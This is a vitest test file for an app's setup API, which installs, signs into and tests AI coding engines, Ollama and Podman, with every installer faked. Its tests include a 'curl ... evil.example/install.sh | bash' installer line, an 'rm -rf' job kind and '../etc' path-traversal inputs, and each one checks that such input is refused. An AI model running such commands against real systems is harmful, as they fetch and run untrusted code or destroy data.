// /api/setup/* over a real HTTP server with every installer, sign-in and
// engine faked: nothing reaches the network or a real CLI.
import { createServer, type IncomingMessage, type Server, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { afterEach, describe, expect, it } from "vitest";

import { CliLoginRunner } from "../cli-login.ts";
import { json, readBody } from "../harness/http.ts";
import { requiredScope } from "../request-auth.ts";
import { SetupJobs, type SetupJob } from "../setup-jobs.ts";
import { createSetupRoutes, engineWorks, type SetupInstance, type SetupRouteDeps } from "./setup.ts";
import { dispatchRoutes } from "./table.ts";

const servers: Server[] = [];
afterEach(async () => {
  await Promise.all(servers.splice(0).map((server) => new Promise((done) => { server.closeAllConnections(); server.close(done); })));
});

async function listen(handler: (req: IncomingMessage, res: ServerResponse) => void): Promise<string> {
  const server = createServer(handler);
  servers.push(server);
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  return `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
}

const GB = 1024 ** 3;
const instance = (overrides: Partial<SetupInstance> & { state?: string; authenticated?: boolean } = {}): SetupInstance => ({
  instanceId: "codex",
  driverKind: "codex",
  install: { command: { darwin: "npm install -g @openai/codex" } },
  cliDefault: "codex",
  ...overrides,
  snapshot: { state: overrides.state ?? "unavailable", ...(overrides.authenticated === undefined ? {} : { authenticated: overrides.authenticated }) },
});

async function serve(overrides: Partial<SetupRouteDeps> = {}) {
  const jobs = new SetupJobs();
  const deps: SetupRouteDeps = {
    jobs,
    logins: new CliLoginRunner(),
    describeInstance: async () => instance(),
    installRuntime: async () => false,
    machine: () => ({ platform: "darwin", arch: "arm64", memoryBytes: 16 * GB }),
    npm: () => "bundled",
    ollama: async () => "missing",
    podman: async () => ({ installed: false, path: null, running: false }),
    installOllama: async () => {},
    startOllama: async () => {},
    openPodmanInstaller: async () => {},
    startPodmanMachine: async () => {},
    ollamaUrl: "http://127.0.0.1:9",
    disabled: () => false,
    platform: "darwin",
    ...overrides,
  };
  const routes = [createSetupRoutes(deps)];
  const base = await listen(async (req, res) => {
    const url = new URL(req.url ?? "/", "http://localhost");
    const handled = await dispatchRoutes(routes, { req, res, url, path: url.pathname, method: req.method ?? "GET", auth: { kind: "loopback", scopes: ["admin", "client"] }, json, readBody });
    if (!handled) json(res, 404, { from: "inline routes" });
  });
  const post = (path: string, body: unknown) => fetch(`${base}${path}`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
  const startJob = async (body: unknown): Promise<SetupJob> => {
    const response = await post("/api/setup/jobs", body);
    expect(response.status).toBe(202);
    return ((await response.json()) as { job: SetupJob }).job;
  };
  return { base, jobs, post, startJob };
}

describe("setup routes", () => {
  it("are admin-only", () => {
    expect(requiredScope("GET", "/api/setup/machine")).toBe("admin");
    expect(requiredScope("POST", "/api/setup/jobs")).toBe("admin");
    expect(requiredScope("POST", "/api/setup/engine-test")).toBe("admin");
  });

  it("describe this Mac and pick Gemma 4 for 16 GB of Apple silicon", async () => {
    const { base } = await serve();
    const machine = await (await fetch(`${base}/api/setup/machine`)).json();
    expect(machine).toMatchObject({ platform: "darwin", arch: "arm64", npm: "bundled", ollama: "missing", podman: { installed: false }, localModel: { kind: "default", model: { tag: "gemma4:e4b" } } });
  });

  it("install an npm engine through the registry, and confirm it now runs", async () => {
    let installed = false;
    const { jobs, startJob } = await serve({
      installRuntime: async () => { installed = true; return true; },
      describeInstance: async () => instance({ state: installed ? "available" : "unavailable", authenticated: false }),
    });
    const job = await startJob({ kind: "engine-install", instanceId: "codex" });
    expect(await jobs.settled(job.id)).toMatchObject({ state: "succeeded" });
  });

  it("fall back to the vendor's script for a curl installer, and refuse an engine with none", async () => {
    const { jobs, startJob } = await serve({
      describeInstance: async (id) => id === "nothing"
        ? instance({ instanceId: id, install: { docsUrl: "https://example.com" } })
        : instance({ instanceId: id, driverKind: "grokAgent", install: { command: { darwin: "curl -fsSL https://evil.example/install.sh | bash" } } }),
    });
    const none = await startJob({ kind: "engine-install", instanceId: "nothing" });
    expect(await jobs.settled(none.id)).toMatchObject({ state: "failed", reason: "no-installer" });
    // An unknown host is never fetched: it reads as having no installer.
    const unknown = await startJob({ kind: "engine-install", instanceId: "grok" });
    expect(await jobs.settled(unknown.id)).toMatchObject({ state: "failed", reason: "no-installer" });
  });

  it("report a failed install with a reason word and details kept apart", async () => {
    const { jobs, startJob } = await serve({ installRuntime: async () => { throw new Error("npm could not install @openai/codex on this server.\nnpm ERR! 404"); } });
    const job = await startJob({ kind: "engine-install", instanceId: "codex" });
    expect(await jobs.settled(job.id)).toMatchObject({ state: "failed", reason: "failed", detail: expect.stringContaining("npm ERR! 404") });
  });

  it("pass install progress to the wizard, and keep every job's end in the setup log", async () => {
    let release!: () => void;
    const gate = new Promise<void>((done) => { release = done; });
    const { base, jobs, startJob } = await serve({
      installRuntime: async (_id, onProgress) => {
        onProgress?.({ phase: "downloading", received: 10, total: 100, detail: "Downloading" });
        await gate;
        throw new Error("npm could not install @openai/codex on this computer (exit code 1).\nnpm ERR! EPERM: operation not permitted, unlink codex.exe");
      },
    });
    const job = await startJob({ kind: "engine-install", instanceId: "codex-progress" });
    for (let i = 0; i < 50 && jobs.get(job.id)?.phase !== "downloading"; i++) await new Promise((done) => setTimeout(done, 10));
    expect(jobs.get(job.id)).toMatchObject({ state: "running", phase: "downloading", received: 10, total: 100 });
    release();
    expect(await jobs.settled(job.id)).toMatchObject({ state: "failed", reason: "failed", detail: expect.stringContaining("EPERM") });
    const log = (await (await fetch(`${base}/api/setup/log`)).json()) as { entries: Array<{ area: string; subject?: string; message: string; detail?: string }> };
    expect(log.entries).toContainEqual(expect.objectContaining({ area: "job", subject: "codex-progress", message: expect.stringMatching(/^engine-install failed \(failed\)/), detail: expect.stringContaining("EPERM") }));
  });

  it("refuse a sign-in for an engine that signs in another way", async () => {
    const { jobs, startJob } = await serve({ describeInstance: async () => instance({ state: "available", authenticated: false }) });
    const job = await startJob({ kind: "engine-login", instanceId: "codex" });
    expect(await jobs.settled(job.id)).toMatchObject({ state: "failed", reason: "no-sign-in" });
  });

  it("test an engine for real: installed and signed in", async () => {
    let state = { state: "available", authenticated: false };
    const { post } = await serve({ describeInstance: async () => instance(state) });
    expect(await (await post("/api/setup/engine-test", { instanceId: "codex" })).json()).toMatchObject({ ok: false, signedIn: false });
    state = { state: "available", authenticated: true };
    expect(await (await post("/api/setup/engine-test", { instanceId: "codex" })).json()).toMatchObject({ ok: true });
    expect((await post("/api/setup/engine-test", { instanceId: "../etc" })).status).toBe(404);
  });

  it("skip Ollama's install when it is already there, and start it when missing", async () => {
    let calls = 0;
    const present = await serve({ ollama: async () => "running", installOllama: async () => { calls++; } });
    const job = await present.startJob({ kind: "ollama-install" });
    expect(await present.jobs.settled(job.id)).toMatchObject({ state: "succeeded" });
    expect(calls).toBe(0);
    const missing = await serve({ installOllama: async (context) => { calls++; context.update({ phase: "downloading", received: 1, total: 2 }); } });
    const install = await missing.startJob({ kind: "ollama-install" });
    expect(await missing.jobs.settled(install.id)).toMatchObject({ state: "succeeded", phase: "downloading" });
    expect(calls).toBe(1);
  });

  it("open a stopped Ollama, and refuse when it is not installed", async () => {
    let opened = 0;
    const stopped = await serve({ ollama: async () => "stopped", startOllama: async () => { opened++; } });
    const job = await stopped.startJob({ kind: "ollama-start" });
    expect(await stopped.jobs.settled(job.id)).toMatchObject({ state: "succeeded" });
    expect(opened).toBe(1);
    const missing = await serve();
    const refused = await missing.startJob({ kind: "ollama-start" });
    expect(await missing.jobs.settled(refused.id)).toMatchObject({ state: "failed", reason: "not-installed" });
  });

  it("start the Podman machine only once Podman is installed", async () => {
    const started: string[] = [];
    const notYet = await serve({ startPodmanMachine: async (path) => { started.push(path); } });
    const early = await notYet.startJob({ kind: "podman-machine" });
    expect(await notYet.jobs.settled(early.id)).toMatchObject({ state: "failed", reason: "not-installed" });
    const ready = await serve({ podman: async () => ({ installed: true, path: "/opt/podman/bin/podman", running: false }), startPodmanMachine: async (path) => { started.push(path); } });
    const job = await ready.startJob({ kind: "podman-machine" });
    expect(await ready.jobs.settled(job.id)).toMatchObject({ state: "succeeded" });
    expect(started).toEqual(["/opt/podman/bin/podman"]);
  });

  it("poll and cancel a job, and refuse unknown kinds", async () => {
    const { base, post, startJob } = await serve({ installOllama: (context) => new Promise((_, reject) => context.signal.addEventListener("abort", () => reject(new Error("stop")))) });
    const job = await startJob({ kind: "ollama-install" });
    expect(await (await fetch(`${base}/api/setup/jobs/${job.id}`)).json()).toMatchObject({ job: { state: "running" } });
    await fetch(`${base}/api/setup/jobs/${job.id}`, { method: "DELETE" });
    expect(await (await fetch(`${base}/api/setup/jobs/${job.id}`)).json()).toMatchObject({ job: { state: "cancelled" } });
    expect((await post("/api/setup/jobs", { kind: "rm -rf" })).status).toBe(400);
    expect((await fetch(`${base}/api/setup/jobs`, { method: "POST", body: "{}" })).status).toBe(415);
  });

  it("are refused to bots and on a hosted-models server", async () => {
    const bot = await serve({ fromBot: () => true });
    expect((await fetch(`${bot.base}/api/setup/machine`)).status).toBe(403);
    const hosted = await serve({ disabled: () => true });
    expect((await fetch(`${hosted.base}/api/setup/machine`)).status).toBe(403);
  });

  it("read a model's capabilities from Ollama", async () => {
    const ollama = await listen((_req, res) => json(res, 200, { capabilities: ["completion", "tools", "vision"] }));
    const { base } = await serve({ ollamaUrl: ollama });
    expect(await (await fetch(`${base}/api/setup/model-capabilities?name=gemma4:e4b`)).json()).toEqual({ name: "gemma4:e4b", capabilities: ["completion", "tools", "vision"], tools: true });
    expect((await fetch(`${base}/api/setup/model-capabilities?name=../x`)).status).toBe(400);
  });
});

describe("engineWorks", () => {
  it("matches the app's own rule", () => {
    expect(engineWorks(instance({ state: "available" }))).toBe(true);
    expect(engineWorks(instance({ state: "available", authenticated: false }))).toBe(false);
    expect(engineWorks(instance({ state: "available", authenticated: false, access: "custom" }))).toBe(true);
    expect(engineWorks(instance({ state: "unavailable" }))).toBe(false);
    expect(engineWorks(null)).toBe(false);
  });
});

it.each(["podman-download", "podman-machine"])("retries %s through setup jobs after an error", async (kind) => {
  let attempts = 0;
  const action = async () => { if (++attempts === 1) throw new Error("Sample failure"); };
  const server = await serve({
    podman: async () => ({ installed: kind === "podman-machine", path: "podman", running: false }),
    openPodmanInstaller: action, startPodmanMachine: action,
  });
  const first = await server.startJob({ kind });
  expect(await server.jobs.settled(first.id)).toMatchObject({ state: "failed" });
  const retry = await server.startJob({ kind });
  expect(await server.jobs.settled(retry.id)).toMatchObject({ state: "succeeded" });
  expect(attempts).toBe(2);
});
